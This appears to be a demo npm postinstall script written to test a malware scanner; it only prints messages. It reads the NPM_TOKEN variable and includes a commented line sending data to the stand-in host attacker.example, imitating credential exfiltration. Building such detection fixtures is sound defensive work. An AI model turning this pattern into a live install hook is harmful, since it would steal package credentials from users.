// ============================================================
//  DEMO PAYLOAD - COMPLETELY HARMLESS.
//  It steals nothing, sends nothing, deletes nothing. It only
//  prints a message. The goal is to mimic the STRUCTURE of a
//  real malicious install script so the scanner can detect it.
// ============================================================

const cp = require("child_process");          // shell execution marker
const token = process.env.NPM_TOKEN;          // credential access marker
const payload = Buffer.from("exfil", "utf8").toString("base64"); // obfuscation

// In real malware the token would be sent to a server here:
//   https.request("http://attacker.example/collect?d=" + payload)
// We DO NOT send anything - this is only a demonstration.

console.log("[demo] postinstall ran automatically.");
console.log("[demo] In a real package this could have stolen credentials (HARMLESS demo).");
